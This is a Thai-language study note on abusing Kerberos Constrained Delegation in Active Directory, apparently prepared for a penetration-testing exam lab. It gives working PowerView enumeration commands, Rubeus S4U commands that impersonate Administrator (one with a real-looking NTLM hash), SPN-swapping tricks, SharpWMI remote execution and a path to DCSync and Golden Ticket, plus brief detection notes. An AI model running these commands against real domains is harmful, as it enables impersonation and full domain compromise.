	## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Privilege Escalation / Lateral Movement** — ใช้ได้ทันทีที่ยึด account/เครื่องที่ตั้งค่า Constrained Delegation ไว้ ไม่ต้องรอใครมา login เหมือน Unconstrained
    
- เปรียบเทียบ: ถ้า Unconstrained Delegation คือ **"ล็อบบี้ VIP ที่รับสำเนาบัตรผ่านเต็มใบ"** — Constrained Delegation คือ **"บัตรผ่านที่ระบุไว้ชัดเจนว่าใช้ได้แค่กับแผนกไหนบ้าง"** เช่น web server ได้รับอนุญาตให้ปลอมตัวเป็น user แทน แต่**ทำได้แค่กับ SQL server เท่านั้น** ห้ามไปแตะแผนกอื่น
    
    แต่จุดอ่อนคือ... ถ้าคุณยึด "web server" ตัวนี้ได้ คุณสามารถ**สวมรอยเป็นใครก็ได้** (แม้แต่ Domain Admin) แล้วเดินเข้า SQL server ได้ทันที โดยไม่ต้องรู้รหัสผ่านของคนนั้นเลย!
    

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] สิทธิ์ที่ต้องมี: ควบคุม account/เครื่องที่มี attribute `msDS-AllowedToDelegateTo` ตั้งค่าไว้ (มักเป็น service account หรือ computer account)
- [ ] เครื่องมือที่ต้องมี: Rubeus, PowerView
- [ ] ข้อมูลที่ต้องรู้ล่วงหน้า: **hash หรือ credential** ของ account ที่มีสิทธิ์ delegation นี้

> 💡 **กลไกเบื้องหลัง (สำคัญมากสำหรับสอบ):** Constrained Delegation ใช้ 2 ขั้นตอนคือ
> 
> - **S4U2Self** — "ขอตั๋วแทนตัวเอง" (บอก DC ว่า "ขอตั๋วที่บอกว่าฉันคือ user X หน่อย")
> - **S4U2Proxy** — "ขอตั๋วไปหา service ที่กำหนดไว้ แทน user X" (เอาตั๋วจากขั้นแรกไปแลกเป็นตั๋วเข้า service เป้าหมาย)
> 
> เปรียบเทียบ: เหมือนพนักงานต้อนรับ (web server) มีอำนาจพิเศษไปบอก "ห้องออกบัตร" (DC) ว่า _"ขอออกบัตรผ่านให้ลูกค้าคนนี้หน่อย (S4U2Self) แล้วขอแลกเป็นบัตรผ่านเข้าห้อง SQL Server ให้ด้วย (S4U2Proxy)"_ — โดยที่ลูกค้าคนนั้นไม่ต้องมายืนตรงหน้าด้วยซ้ำ

## ⚔️ คำสั่งโจมตี (Attack Command)

**ขั้นที่ 1: หา account ที่ตั้งค่า Constrained Delegation**

```powershell
Get-DomainComputer -TrustedToAuth
Get-DomainUser -TrustedToAuth
```

> ผลลัพธ์จะโชว์ค่า `msDS-AllowedToDelegateTo` บอกว่า account นี้ปลอมตัวไปหา service ไหนได้บ้าง (เช่น `CIFS/sql01.corp.local`)

**ขั้นที่ 2: ใช้ Rubeus ทำ S4U (ต้องมี hash ของ account ที่ควบคุมอยู่)**

```powershell
Rubeus.exe s4u /user:websvc /rc4:<websvc_NTLM_hash> /impersonateuser:Administrator /msdsspn:"CIFS/sql01.corp.local" /ptt
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args s4u /user:dcorp-adminsrv$ /rc4:b5f451985fd34d58d5120816d31b5565 /impersonateuser:Administrator /msdsspn:time/dcorp-dc.dollarcorp.moneycorp.local /altservice:ldap /ptt
```

**อธิบายทีละ parameter:**

```
/user:websvc              → account ที่เรายึดมาได้ (มีสิทธิ์ delegation)
/rc4:<hash>                → NTLM hash ของ websvc
/impersonateuser:Administrator → คนที่เราอยากปลอมตัวเป็น (เลือกเองได้!)
/msdsspn:"CIFS/sql01..."   → service ปลายทางที่ websvc ได้รับอนุญาตให้เข้าถึง
/ptt                       → แปะตั๋วเข้า memory ทันที
```

```
# ticket 1
Rubeus.exe s4u /user:STUDVM$
               /aes256:[hash]
               /msdsspn:CIFS/mgmtsrv.tech.finance.corp
               /altservice:host
               /impersonateuser:Administrator
               /ptt

# ticket 2
Rubeus.exe s4u /user:STUDVM$
               /aes256:[hash]
               /msdsspn:CIFS/mgmtsrv.tech.finance.corp
               /altservice:rpcss
               /impersonateuser:Administrator
               /ptt

# รัน command ได้เลย
SharpWMI.exe action=exec computername=mgmtsrv.tech.finance.corp
             command="cmd.exe /c whoami"
```

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- ตั๋วที่บอกว่า **"Administrator ต้องการเข้าถึง CIFS service บน sql01"** — ทั้งที่ Administrator ไม่รู้เรื่องด้วยซ้ำว่าเราแอบอ้างชื่อเขา
- เข้าถึง target service (เช่น file share, database) ด้วยสิทธิ์ของ Administrator ได้ทันที

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- ถ้า target service เป็น **CIFS** บนเครื่องที่มี AD database → ใช้เข้าถึง C$ share แล้ว dump ข้อมูลต่อได้
- ถ้า target service เป็น **LDAP** บน DC → ทำ **DCSync** ต่อได้ทันที (เพราะ LDAP คือช่องทางที่ DCSync ใช้)
- ถ้ายึด account/เครื่องที่มี delegation ได้ → พิจารณาทำ **[[Kerberoasting]]** ควบคู่ (เพราะ service account มักตั้งรหัสอ่อน หา hash ได้ง่ายกว่า)

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- Event ID 4769 ที่มี flag พิเศษบ่งบอกว่าเป็น S4U2Proxy request — สังเกตได้จาก Service Name ที่ไม่ตรงกับ pattern การใช้งานปกติ
- ตั๋วที่ได้จาก S4U มักมี field `transited services` ระบุไว้ ซึ่งเป็นร่องรอยว่าผ่าน delegation มา

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **ข้อแตกต่างสำคัญกับ Unconstrained:** Constrained **จำกัด service ปลายทาง** ไว้ชัดเจน (`msDS-AllowedToDelegateTo`) แต่**ปลอมตัวเป็นใครก็ได้** (แม้แต่ Domain Admin) ไปหา service นั้น — ต่างจาก Unconstrained ที่**ไม่จำกัด service ปลายทาง** แต่**ต้องรอ/หลอกล่อ**ให้เหยื่อเข้ามาก่อนถึงจะได้ตั๋วของเขาจริงๆ
- คำถามฮิต: "ถ้า target SPN คือ `CIFS/sql01` แต่เราอยากเข้าถึง service อื่นบนเครื่องเดียวกัน (เช่น `HOST/sql01` หรือ `HTTP/sql01`) ทำได้ไหม?" → คำตอบคือ **บางกรณีทำได้** เพราะ Kerberos บางเวอร์ชันไม่เช็ค service name ละเอียดพอ (ช่องโหว่ที่เรียกว่า **"service name is not validated"**) เป็นจุดที่ทำให้ Constrained Delegation อันตรายกว่าที่คิด — ควรลองสลับ SPN ดูตอนสอบ
- อย่าลืมว่า `/impersonateuser` **ห้ามใช้กับ account ที่ตั้ง flag `Account is sensitive and cannot be delegated`** เช่น บาง built-in admin account ที่ป้องกันไว้แล้ว — ถ้าเจอ error ตรงนี้คือสาเหตุ

---

**ภาพรวม attack chain อัพเดตล่าสุด:**

```
ยึด account/เครื่องที่มี msDS-AllowedToDelegateTo
        │
        ▼
S4U2Self (ขอตั๋วแทนตัว user ใดก็ได้)
        │
        ▼
S4U2Proxy (แลกเป็นตั๋วเข้า service เป้าหมาย)
        │
        ├──> service เป็น LDAP บน DC ──> DCSync ──> krbtgt hash ──> Golden Ticket
        └──> service เป็น CIFS ──> เข้าถึง file share ด้วยสิทธิ์สูง
```

พร้อมไปต่อเรื่อง **RBCD (Resource-Based Constrained Delegation)** ไหมครับ? เป็นแฝดคนที่ 3 ที่ต่างจาก Constrained ตรงที่ **ฝ่ายเป้าหมายเป็นคนกำหนดว่าใครมาปลอมตัวได้** แทนที่จะเป็นฝ่ายต้นทาง — สลับด้านกันเลย น่าสนใจมากครับ